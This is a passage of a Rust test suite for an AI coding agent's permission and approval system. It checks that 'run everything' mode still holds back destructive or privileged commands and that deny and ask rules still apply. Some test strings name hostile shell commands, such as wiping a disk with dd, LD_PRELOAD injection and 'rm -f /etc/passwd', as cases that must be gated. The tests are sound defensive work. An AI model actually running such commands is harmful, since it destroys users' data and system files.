        },
    };
    let denied = execute_pending_tools_async(
        &[privilege],
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        &[],
        &[allow, deny],
        &[grant],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    assert!(denied.pending.is_empty());
    assert_eq!(denied.results.len(), 1);
    assert!(denied.results[0].output.contains("Denied"));
}

#[tokio::test]
async fn yolo_runs_shell_floor_code_and_keeps_prompting_for_destructive_ops() {
    assert!(!crate::parity_backend::command_is_yolo_residual(
        "python3 - <<'PY'\nprint(1)\nPY"
    ));
    assert!(!crate::parity_backend::command_is_yolo_residual(
        "bash -c 'printf ok'"
    ));
    assert!(!crate::parity_backend::command_is_yolo_residual(
        "curl https://example.com"
    ));
    assert!(crate::parity_backend::command_is_yolo_residual("sudo ls"));
    assert!(crate::parity_backend::command_is_yolo_residual("doas ls"));
    assert!(crate::parity_backend::command_is_yolo_residual(
        "dd if=/dev/zero of=/dev/disk"
    ));
    assert!(crate::parity_backend::command_is_yolo_residual(
        "git reset --hard"
    ));
    assert!(crate::parity_backend::command_is_yolo_residual(
        "git push --force"
    ));
    assert!(crate::parity_backend::command_is_yolo_residual(
        "LD_PRELOAD=/tmp/x.so ./prog"
    ));
    assert!(crate::parity_backend::command_is_yolo_residual(
        "find . -name target -delete"
    ));
    assert!(!yolo_runs_explicit_ask(
        &ApprovalMode::Allowlist,
        "run_command",
        &serde_json::json!({"command": "bash -c 'printf ok'"})
    ));
    assert!(!yolo_runs_explicit_ask(
        &ApprovalMode::RunEverything,
        "write_file",
        &serde_json::json!({"command": "bash -c 'printf ok'"})
    ));
    assert!(yolo_runs_explicit_ask(
        &ApprovalMode::RunEverything,
        "run_command",
        &serde_json::json!({"command": "bash -c 'printf ok'"})
    ));
    let temp = tempfile::tempdir().unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let shell = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-code".into(),
        name: "run_command".into(),
        arguments: serde_json::json!({"command": "bash -c 'printf ran'"}).to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let outcome = execute_pending_tools_async(
        &[shell],
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    assert!(
        outcome.pending.is_empty(),
        "run-everything runs shell-floor code: {:?}",
        outcome.pending
    );
    assert_eq!(outcome.results.len(), 1);
    assert!(
        outcome.results[0].output.contains("ran"),
        "{}",
        outcome.results[0].output
    );
}

#[tokio::test]
async fn rich_ask_still_prompts_while_yolo_runs_prepared_compound_shell() {
    let temp = tempfile::tempdir().unwrap();
    let target = temp.path().join("blocked.txt");
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let write = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-ask".into(),
        name: "write_file".into(),
        arguments: serde_json::json!({"path":target,"content":"blocked"}).to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let ask = crate::permission::PermissionRule {
        decision: crate::permission::PermissionDecision::Ask,
        matcher: crate::permission::PermissionMatcher::Tool {
            tool: "write_file".into(),
        },
    };
    let asked = execute_pending_tools_async(
        &[write],
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        &[],
        &[ask],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    assert!(asked.results.is_empty());
    assert!(matches!(
        asked.pending.as_slice(),
        [crate::interaction::PendingManualResolution::Approval(_)]
    ));
    assert!(!target.exists());

    let shell = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-unsafe".into(),
        name: "run_command".into(),
        arguments: serde_json::json!({
            "command": format!("printf blocked > {}", target.display())
        })
        .to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let unsafe_outcome = execute_pending_tools_async(
        &[shell],
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    assert_eq!(unsafe_outcome.results.len(), 1);
    assert!(unsafe_outcome.pending.is_empty());
    assert_eq!(std::fs::read_to_string(target).unwrap(), "blocked");
}

#[cfg(unix)]
#[tokio::test]
async fn rich_path_deny_matches_canonical_symlink_target_before_execution() {
    use std::os::unix::fs::symlink;

    let temp = tempfile::tempdir().unwrap();
    let target = temp.path().join("target.txt");
    let link = temp.path().join("link.txt");
    std::fs::write(&target, "original").unwrap();
    symlink(&target, &link).unwrap();
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let call = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-canonical-deny".into(),
        name: "write_file".into(),
        arguments: serde_json::json!({"path":link,"content":"changed"}).to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let deny = crate::permission::PermissionRule {
        decision: crate::permission::PermissionDecision::Deny,
        matcher: crate::permission::PermissionMatcher::Path {
            tool: "write_file".into(),
            path_pattern: std::fs::canonicalize(&target)
                .unwrap()
                .to_string_lossy()
                .into_owned(),
        },
    };

    let outcome = execute_pending_tools_async(
        &[call],
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        &[],
        &[deny],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;

    assert_eq!(outcome.results.len(), 1);
    assert_eq!(outcome.results[0].status, ResolvedToolStatus::Error);
    assert_eq!(std::fs::read_to_string(target).unwrap(), "original");
}

#[test]
fn permission_delete_failure_preserves_manager_filter_selection_and_confirmation() {
    let mut state = AppState {
        permission_manager_generation: 7,
        permission_manager: Some(crate::app::PermissionManagerState {
            filter: "cargo".into(),
            selected_idx: 1,
            entries: vec![
                crate::app::PermissionManagerEntry {
                    source: crate::app::PermissionEntrySource::Rich(0),
                    decision: crate::permission::PermissionDecision::Ask,
                    matcher: "run_command · cargo test".into(),
                },
                crate::app::PermissionManagerEntry {
                    source: crate::app::PermissionEntrySource::Session(0),
                    decision: crate::permission::PermissionDecision::Allow,
                    matcher: "read_file".into(),
                },
            ],
            confirmation: Some(crate::app::PermissionDeleteConfirmation {
                source: crate::app::PermissionEntrySource::Rich(0),
                label: "Ask · run_command · cargo test".into(),
                delete_selected: true,
            }),
            busy: true,
            writes_enabled: true,
            generation: 7,
            error: None,
            notice: None,
        }),
        ..AppState::default()
    };
    let mut config = CaConfig::default_config();
    config.permission_rules = vec![crate::permission::PermissionRule {
        decision: crate::permission::PermissionDecision::Ask,
        matcher: crate::permission::PermissionMatcher::CommandPrefix {
            prefix: vec!["cargo".into(), "test".into()],
        },
    }];

    apply_permission_delete_result(
        &mut state,
        &mut config,
        PermissionDeleteTaskResult {
            generation: 7,
            source: crate::app::PermissionEntrySource::Rich(0),
            result: Err("simulated filesystem failure".into()),
        },
    );

    let manager = state.permission_manager.as_ref().unwrap();
    assert_eq!(manager.filter, "cargo");
    assert_eq!(manager.selected_idx, 1);
    assert!(manager.confirmation.is_some());
    assert!(!manager.busy);
    assert!(manager.error.as_deref().unwrap().contains("filesystem"));
    assert_eq!(config.permission_rules.len(), 1);
}

#[tokio::test]
async fn tui_skill_activation_updates_next_provider_request_without_rebuilding_epoch() {
    let temp = tempfile::tempdir().unwrap();
    let skill_dir = temp.path().join("skills/deploy");
    std::fs::create_dir_all(&skill_dir).unwrap();
    std::fs::write(
        skill_dir.join("SKILL.md"),
        "---\nname: deploy\ndescription: Deploy carefully\n---\nTUI-ACTIVE-SKILL-INSTRUCTIONS",
    )
    .unwrap();
    let registry = skills::SkillRegistry::discover(
        skills::SkillRoots {
            project: Some(temp.path().join("skills")),
            project_boundary: Some(temp.path().to_path_buf()),
            user: None,
            compatibility: Vec::new(),
        },
        &[],
    );
    let (base_url, captured) = test_provider_sequence(vec![
        ("400 Bad Request", Vec::new()),
        ("400 Bad Request", Vec::new()),
    ])
    .await;
    let (mut state, mut config) = btw_state_and_config(base_url.clone());
    config.providers.get_mut("local").unwrap().protocol = agent::ProviderProtocol::OpenAiResponses;
    state.cwd = temp.path().display().to_string();
    state.workspace = workspace::WorkspaceContext::from_primary(
        temp.path().to_path_buf(),
        temp.path().to_path_buf(),
    );
    state.skills = std::sync::Arc::new(std::sync::Mutex::new(registry));
    state.active_turn_route = Some(fallback::TurnProviderRoute::primary("local", "side-model"));
    state.retry_boundary = Some(RetryBoundary::continuation(0, 2));
    let tools = agent::registry::ToolRegistry::builtins()
        .definitions(agent::registry::ToolProfile::Main)
        .into_iter()
        .filter(|tool| tool.function.name == "activate_skill")
        .collect::<Vec<_>>();
    let frozen = crate::app::ActiveTurnPromptState {
        stable_system: "FROZEN NON-SKILL INSTRUCTIONS\nFROZEN SKILL GUIDANCE".into(),
        logical_turn_system: "frozen logical data".into(),
        logical_turn_retrieved_spans: retrieved_content::full_span("frozen logical data"),
        skill_prompt: "FROZEN SKILL GUIDANCE".into(),
        transient_user_prompts: vec!["frozen goal instruction".into()],
        pasted_images: Vec::new(),
        canonical_tools: Some(tools),
    };
    state.active_turn_prompt = Some(frozen.clone());
    state.messages.truncate(1);
    let source = agent::stream::ProviderStateSourceV1::from_route(
        "local",
        agent::ProviderProtocol::OpenAiResponses,
        &base_url,
    )
    .unwrap();
    let calls =
        [("call-missing", "missing"), ("call-deploy", "deploy")].map(|(id, skill)| ToolCall {
            observation: None,
            output_source: None,
            id: id.into(),
            name: "activate_skill".into(),
            arguments: serde_json::json!({"id":skill}).to_string(),
            arguments_retrieved_spans: Vec::new(),
            status: ToolStatus::Pending,
            output: None,
            started_at: None,
        });
    let native_items = calls
        .iter()
        .enumerate()
        .map(
            |(output_index, call)| agent::stream::ProviderResponseItem::ResponsesOutput {
                privacy_prefix_sha256: None,
                source: source.clone(),
                output_index,
                item: serde_json::json!({
                    "type":"function_call", "id":format!("fc-{output_index}"),
                    "call_id":call.id, "name":call.name,
                    "arguments":call.arguments, "status":"completed"
                }),
            },
        )
        .collect::<Vec<_>>();
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: String::new(),
        tool_calls: Some(calls.to_vec()),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: native_items.clone(),
    });
    state.turn_recovery.begin(Some(0), state.stream_generation);
    let recovery_request = turn_recovery::FrozenRequest {
        client: agent::AgentClient::with_request_store(
            "local",
            &config.providers["local"],
            "side-model",
            state.request_store.clone(),
        ),
        prepared: request::PreparedModelRequest::new(
            request::RequestKind::MainTurn,
            "local",
            "side-model",
            agent::AgentClient::build_messages(Some(&frozen.stable_system), &[], None, &[])
                .unwrap(),
            Vec::new(),
            Default::default(),
        ),
    };
    let generation = state.stream_generation;
    capture_recovery_request(&mut state, recovery_request, generation);
    let recovery_before = serde_json::to_value(
        &state
            .turn_recovery
            .context
            .as_ref()
            .unwrap()
            .frozen
            .as_ref()
            .unwrap()
            .prepared
            .messages,
    )
    .unwrap();
    let route_before = state.active_turn_route.clone();
    let retry_before = state.retry_boundary;
    state.context_breakdown = Some(current_context_breakdown(&state, &config));
    let breakdown_before = state.context_breakdown.clone();
    for (index, expected) in [
        (0, ResolvedToolStatus::Error),
        (1, ResolvedToolStatus::Done),
    ] {
        let outcome = execute_pending_tools_async(
            std::slice::from_ref(&calls[index]),
            &ApprovalMode::Allowlist,
            &state.workspace,
            2,
            &[],
            &[],
            &[],
            sandbox::SandboxMode::PolicyOnly,
            jobs::JobOwner::process(),
            &state.skills,
            &test_work_state(),
            None,
            None,
            None,
            &test_hook_runner(),
            None,
        )
        .await;
        assert!(outcome.pending.is_empty());
        assert_eq!(outcome.results.len(), 1);
        assert_eq!(outcome.results[0].status, expected);
        let result = &outcome.results[0];
        let status = if index == 0 {
            ToolStatus::Error
        } else {
            ToolStatus::Done
        };
        apply_tool_result(&mut state, &result.tool_id, &result.output, status.clone());
        if index == 0 {
            assert_eq!(
                state.active_turn_prompt.as_ref().unwrap().stable_system,
                frozen.stable_system
            );
            assert_eq!(
                state.active_turn_prompt.as_ref().unwrap().skill_prompt,
                frozen.skill_prompt
            );
            assert_eq!(state.context_breakdown, breakdown_before);
            assert!(!state.skills.lock().unwrap().is_active("deploy"));
        } else {
            assert!(state.context_breakdown.is_none());
            apply_tool_result(&mut state, &result.tool_id, &result.output, status);
        }
    }
    let block = state
        .skills
        .lock()
        .unwrap()
        .active_prompt_for("deploy")
        .unwrap();
    let prompt = state.active_turn_prompt.as_ref().unwrap();
    assert_eq!(
        prompt.stable_system,
        format!("{}{}", frozen.stable_system, block)
    );
    assert_eq!(
        prompt.skill_prompt,
        format!("{}{}", frozen.skill_prompt, block)
    );
    assert_eq!(prompt.logical_turn_system, frozen.logical_turn_system);
    assert_eq!(
        prompt.logical_turn_retrieved_spans,
        frozen.logical_turn_retrieved_spans
    );
    assert_eq!(prompt.transient_user_prompts, frozen.transient_user_prompts);
    assert_eq!(prompt.pasted_images, frozen.pasted_images);
    assert_eq!(
        serde_json::to_value(&prompt.canonical_tools).unwrap(),
        serde_json::to_value(&frozen.canonical_tools).unwrap()
    );
    assert_eq!(state.active_turn_route, route_before);
    assert_eq!(state.retry_boundary, retry_before);
    assert_eq!(state.messages.last().unwrap().response_items, native_items);
    let recovery = state.turn_recovery.context.as_ref().unwrap();
    assert_eq!(
        recovery.prompt.as_ref().unwrap().stable_system,
        frozen.stable_system
    );
    assert_eq!(
        serde_json::to_value(&recovery.frozen.as_ref().unwrap().prepared.messages).unwrap(),
        recovery_before
    );

    let (tx, mut rx) = mpsc::unbounded_channel();
    let mut handle = None;
    for _ in 0..2 {
        continue_after_tool_resolutions(&mut state, &config, &tx, &mut handle);
        tokio::time::timeout(
            std::time::Duration::from_secs(5),
            handle.take().expect("continuation starts"),
        )
        .await
        .unwrap()
        .unwrap();
        assert_eq!(
            state.request_store.snapshot().unwrap().kind,
            request::RequestKind::ToolContinuation
        );
        while let Ok(event) = rx.try_recv() {
            if let StreamMsg::Error { error, .. } = event {
                assert!(matches!(
                    error,
                    agent::stream::ProviderError::Http { status: 400, .. }
                ));
            }
        }
    }
    let requests = tokio::time::timeout(std::time::Duration::from_secs(5), captured)
        .await
        .unwrap()
        .unwrap();
    assert_eq!(requests.len(), 2);
    for request in requests {
        let body = test_http_json(&request);
        let input = body["input"].as_array().unwrap();
        let system = input[0]["content"].as_str().unwrap();
        assert_eq!(system, format!("{}{}", frozen.stable_system, block));
        assert_eq!(system.matches("TUI-ACTIVE-SKILL-INSTRUCTIONS").count(), 1);
        let replayed = input
            .iter()
            .filter(|item| item["type"] == "function_call")
            .collect::<Vec<_>>();
        assert_eq!(replayed.len(), native_items.len());
        for (replayed, native) in replayed.iter().zip(&native_items) {
            let agent::stream::ProviderResponseItem::ResponsesOutput { item, .. } = native else {
                unreachable!();
            };
            assert_eq!(*replayed, item);
        }
    }
}

#[tokio::test]
async fn model_skill_activation_is_exact_automatic_and_policy_bounded() {
    let temp = tempfile::tempdir().unwrap();
    let skill_dir = temp.path().join("skills/deploy");
    std::fs::create_dir_all(&skill_dir).unwrap();
    std::fs::write(
        skill_dir.join("SKILL.md"),
        "---\nname: deploy\ndescription: Deploy\n---\nbody",
    )
    .unwrap();
    let skills = std::sync::Arc::new(std::sync::Mutex::new(skills::SkillRegistry::discover(
        skills::SkillRoots {
            project: Some(temp.path().join("skills")),
            project_boundary: Some(temp.path().to_path_buf()),
            user: None,
            compatibility: Vec::new(),
        },
        &[],
    )));
    let call = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-skill".into(),
        name: "activate_skill".into(),
        arguments: serde_json::json!({"id":"deploy"}).to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();

    let automatic = execute_pending_tools_async(
        std::slice::from_ref(&call),
        &ApprovalMode::Allowlist,
        &workspace,
        2,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &skills,
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    assert!(automatic.pending.is_empty());
    assert_eq!(automatic.results.len(), 1);
    assert_eq!(automatic.results[0].status, ResolvedToolStatus::Done);
    assert!(skills.lock().unwrap().is_active("deploy"));

    let unknown = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-unknown-skill".into(),
        name: "activate_skill".into(),
        arguments: serde_json::json!({"id":"missing"}).to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let rejected = execute_pending_tools_async(
        &[unknown],
        &ApprovalMode::Allowlist,
        &workspace,
        2,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &skills,
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    assert!(rejected.pending.is_empty());
    assert_eq!(rejected.results.len(), 1);
    assert_eq!(rejected.results[0].status, ResolvedToolStatus::Error);
    assert!(rejected.results[0].output.contains("unknown skill ID"));

    let explicit_ask = execute_pending_tools_async(
        std::slice::from_ref(&call),
        &ApprovalMode::Allowlist,
        &workspace,
        2,
        &[],
        &[crate::permission::PermissionRule {
            decision: crate::permission::PermissionDecision::Ask,
            matcher: crate::permission::PermissionMatcher::Tool {
                tool: "activate_skill".into(),
            },
        }],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &skills,
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    assert!(explicit_ask.results.is_empty());
    assert!(matches!(
        explicit_ask.pending.as_slice(),
        [crate::interaction::PendingManualResolution::Approval(_)]
    ));

    let denied = execute_pending_tools_async(
        std::slice::from_ref(&call),
        &ApprovalMode::Allowlist,
        &workspace,
        2,
        &[crate::config::ApprovalRule::DenyTool(
            "activate_skill".into(),
        )],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &skills,
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    assert!(denied.pending.is_empty());
    assert_eq!(denied.results[0].status, ResolvedToolStatus::Error);
    assert!(denied.results[0].output.contains("Denied"));

    let later_write = ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: "call-write".into(),
        name: "write_file".into(),
        arguments: serde_json::json!({"path":"later.txt","content":"still gated"}).to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    };
    let gated = execute_pending_tools_async(
        &[later_write],
        &ApprovalMode::Allowlist,
        &workspace,
        2,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &skills,
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    assert!(gated.results.is_empty());
    assert!(matches!(
        gated.pending.as_slice(),
        [crate::interaction::PendingManualResolution::Approval(_)]
    ));
    assert!(!temp.path().join("later.txt").exists());
}

#[tokio::test]
async fn identical_calls_with_distinct_ids_execute_independently() {
    let temp = tempfile::tempdir().unwrap();
    let command = "printf called";
    let calls = ["call_1", "call_2"].map(|id| ToolCall {
        observation: None,
        output_source: None,
        arguments_retrieved_spans: Vec::new(),
        id: id.into(),
        name: "run_command".into(),
        arguments: serde_json::json!({"command": command}).to_string(),
        status: ToolStatus::Pending,
        output: None,
        started_at: None,
    });
    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let outcome = execute_pending_tools_async(
        &calls,
        &ApprovalMode::RunEverything,
        &workspace,
        5,
        &[],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;
    let results = outcome.results;

    assert_eq!(results.len(), 2);
    assert_eq!(results[0].tool_id, "call_1");
    assert_eq!(results[1].tool_id, "call_2");
    assert!(results
        .iter()
        .all(|result| result.status == ResolvedToolStatus::Done));
    assert!(results
        .iter()
        .all(|result| result.output.contains("called")));
    assert!(outcome.pending.is_empty());
}

#[tokio::test]
async fn mixed_interaction_and_approval_batch_preserves_call_order() {
    let temp = tempfile::tempdir().unwrap();
    let readable = temp.path().join("readable.txt");
    std::fs::write(&readable, "content").unwrap();
    let calls = vec![
        ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-1".into(),
            name: "request_user_input".into(),
            arguments: serde_json::json!({
                "question":"Choose",
                "kind":"single_choice",
                "choices":[{"label":"One"}]
            })
            .to_string(),
            status: ToolStatus::Pending,
            output: None,
            started_at: None,
        },
        ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-2".into(),
            name: "write_file".into(),
            arguments: serde_json::json!({"path":"unused", "content":"unused"}).to_string(),
            status: ToolStatus::Pending,
            output: None,
            started_at: None,
        },
        ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-3".into(),
            name: "read_file".into(),
            arguments: serde_json::json!({"path": readable}).to_string(),
            status: ToolStatus::Pending,
            output: None,
            started_at: None,
        },
        ToolCall {
            observation: None,
            output_source: None,
            arguments_retrieved_spans: Vec::new(),
            id: "call-4".into(),
            name: "ask_question".into(),
            arguments: serde_json::json!({"question":"Legacy?"}).to_string(),
            status: ToolStatus::Pending,
            output: None,
            started_at: None,
        },
    ];

    let workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    let outcome = execute_pending_tools_async(
        &calls,
        &ApprovalMode::Allowlist,
        &workspace,
        2,
        &[config::ApprovalRule::AllowTool("read_file".into())],
        &[],
        &[],
        sandbox::SandboxMode::PolicyOnly,
        jobs::JobOwner::process(),
        &test_skill_registry(),
        &test_work_state(),
        None,
        None,
        None,
        &test_hook_runner(),
        None,
    )
    .await;

    assert!(outcome.results.is_empty());
    assert_eq!(
        outcome
            .pending
            .iter()
            .map(crate::interaction::PendingManualResolution::tool_call_id)
            .collect::<Vec<_>>(),
        vec!["call-1", "call-2", "call-3", "call-4"]
    );
    assert!(matches!(
        outcome.pending[0],
        crate::interaction::PendingManualResolution::Interaction(_)
    ));
    assert!(matches!(
        outcome.pending[1],
        crate::interaction::PendingManualResolution::Approval(_)
    ));
    assert!(matches!(
        outcome.pending[2],
        crate::interaction::PendingManualResolution::Execution(_)
    ));
}

#[test]
fn pending_approvals_reclassify_only_after_matching_live_authority() {
    let root = tempfile::tempdir().unwrap();
    let path = root.path().join("sample.rs");
    std::fs::write(&path, "old\n").unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(root.path()).unwrap();
    state.approval = ApprovalMode::Allowlist;
    let mut config = CaConfig::default();
    let approval = PendingApproval {
        tool_name: "edit_file".into(),
        tool_args: serde_json::json!({
            "path": path,
            "old_string": "old",
            "new_string": "new"
        })
        .to_string(),
        tool_id: "call-1".into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    };
    assert!(reclassify_pending_approval(&state, &config, &approval).is_none());

    let arguments: serde_json::Value = serde_json::from_str(&approval.tool_args).unwrap();
    state
        .session_grants
        .lock()
        .unwrap()
        .add(permission::derive_session_grant("edit_file", &arguments).unwrap())
        .unwrap();
    let execution = reclassify_pending_approval(&state, &config, &approval).unwrap();
    assert!(execution.pre_resolved.is_none());
    for (id, old, new) in [("call-2", "new", "newer"), ("call-3", "newer", "newest")] {
        let later = PendingApproval {
            tool_id: id.into(),
            tool_args: serde_json::json!({
                "path": path,
                "old_string": old,
                "new_string": new
            })
            .to_string(),
            ..approval.clone()
        };
        assert!(reclassify_pending_approval(&state, &config, &later).is_some());
    }
    let different_path = root.path().join("different.rs");
    std::fs::write(&different_path, "old\n").unwrap();
    let different = PendingApproval {
        tool_id: "call-4".into(),
        tool_args: serde_json::json!({
            "path": different_path,
            "old_string": "old",
            "new_string": "new"
        })
        .to_string(),
        ..approval.clone()
    };
    assert!(reclassify_pending_approval(&state, &config, &different).is_none());

    config.permission_rules.push(permission::PermissionRule {
        decision: permission::PermissionDecision::Ask,
        matcher: permission::PermissionMatcher::Path {
            tool: "edit_file".into(),
            path_pattern: format!("{}/**", root.path().display()),
        },
    });
    assert!(reclassify_pending_approval(&state, &config, &approval).is_none());

    config.permission_rules.clear();
    config.permission_rules.push(permission::PermissionRule {
        decision: permission::PermissionDecision::Deny,
        matcher: permission::PermissionMatcher::Path {
            tool: "edit_file".into(),
            path_pattern: format!("{}/**", root.path().display()),
        },
    });
    let denied = reclassify_pending_approval(&state, &config, &approval).unwrap();
    assert!(matches!(
        denied.pre_resolved,
        Some(crate::agent::registry::ToolExecutionResult::Denied(_))
    ));
}

#[test]
fn modes_and_exact_current_run_grants_reclassify_compound_shell_without_widening() {
    let root = tempfile::tempdir().unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(root.path()).unwrap();
    state.approval = ApprovalMode::RunEverything;
    let config = CaConfig::default();
    let arguments = serde_json::json!({
        "command":"cargo fmt --all --check && cargo build",
        "cwd":root.path(),
        "background":false,
        "network":false
    });
    let approval = PendingApproval {
        tool_name: "run_command".into(),
        tool_args: arguments.to_string(),
        tool_id: "call-shell".into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    };
    assert!(reclassify_pending_approval(&state, &config, &approval).is_some());
    let network_approval = PendingApproval {
        network_requested: true,
        ..approval.clone()
    };
    let network_execution =
        reclassify_pending_approval(&state, &config, &network_approval).unwrap();
    assert!(network_execution.network_allowed);
    state
        .session_grants
        .lock()
        .unwrap()
        .add(permission::derive_session_grant("run_command", &arguments).unwrap())
        .unwrap();
    assert!(reclassify_pending_approval(&state, &config, &approval).is_some());
    state.approval = ApprovalMode::Allowlist;
    assert!(reclassify_pending_approval(&state, &config, &approval).is_some());

    let mut other = approval.clone();
    other.tool_args = serde_json::json!({
        "command":"cargo fmt --all",
        "cwd":root.path(),
        "background":false,
        "network":false
    })
    .to_string();
    assert!(reclassify_pending_approval(&state, &config, &other).is_none());
}

#[test]
fn yolo_runs_workspace_rm_and_still_cards_an_outside_path_and_an_ask_rule() {
    let root = tempfile::tempdir().unwrap();
    let inside = root.path().join("note.txt");
    let other = root.path().join("other.txt");
    std::fs::write(&inside, "a\n").unwrap();
    std::fs::write(&other, "b\n").unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(root.path()).unwrap();
    state.approval = ApprovalMode::RunEverything;
    let config = CaConfig::default();
    let approval = |command: &str, id: &str| PendingApproval {
        tool_name: "run_command".into(),
        tool_args: serde_json::json!({
            "command": command,
            "cwd": root.path(),
            "background": false,
            "network": false
        })
        .to_string(),
        tool_id: id.into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    };
    let one = approval(&format!("rm -f {}", inside.display()), "rm-1");
    let two = approval(
        &format!("rm -f {} && rm -f {}", inside.display(), other.display()),
        "rm-2",
    );
    assert!(reclassify_pending_approval(&state, &config, &one).is_some());
    assert!(reclassify_pending_approval(&state, &config, &two).is_some());
    state.approval = ApprovalMode::Allowlist;
    assert!(reclassify_pending_approval(&state, &config, &one).is_none());
    state.approval = ApprovalMode::RunEverything;
    let mut asking = config.clone();
    asking.permission_rules.push(permission::PermissionRule {
        decision: permission::PermissionDecision::Ask,
        matcher: permission::PermissionMatcher::Tool {
            tool: "run_command".into(),
        },
    });
    assert!(reclassify_pending_approval(&state, &asking, &one).is_none());
    let outside = approval("rm -f /etc/passwd", "rm-out");
    assert!(reclassify_pending_approval(&state, &config, &outside).is_none());
}

#[test]
fn auto_review_snapshot_runs_an_edit_and_still_cards_push_and_bash() {
    let root = tempfile::tempdir().unwrap();
    let file = root.path().join("note.txt");
    std::fs::write(&file, "old\n").unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(root.path()).unwrap();
    state.approval = ApprovalMode::AutoReview;
    let config = CaConfig::default();
    let edit = PendingApproval {
        tool_name: "search_replace".into(),
        tool_args: serde_json::json!({"path": file, "old_string": "old", "new_string": "new"})
            .to_string(),
        tool_id: "edit".into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    };
    let command = |command: &str, id: &str| PendingApproval {
        tool_name: "run_command".into(),
        tool_args: serde_json::json!({"command": command, "cwd": root.path()}).to_string(),
        tool_id: id.into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    };
    assert!(state.automatic_review.snapshot_ok.is_none());
    assert!(snapshot_then_reclassify(&mut state, &config, &edit).is_some());
    assert_eq!(state.automatic_review.snapshot_ok, Some(false));
    assert!(snapshot_then_reclassify(
        &mut state,
        &config,
        &command("git push origin main", "push")
    )
    .is_none());
    assert!(std::process::Command::new("git")
        .args(["init", "-b", "main"])
        .current_dir(root.path())
        .stdout(std::process::Stdio::null())
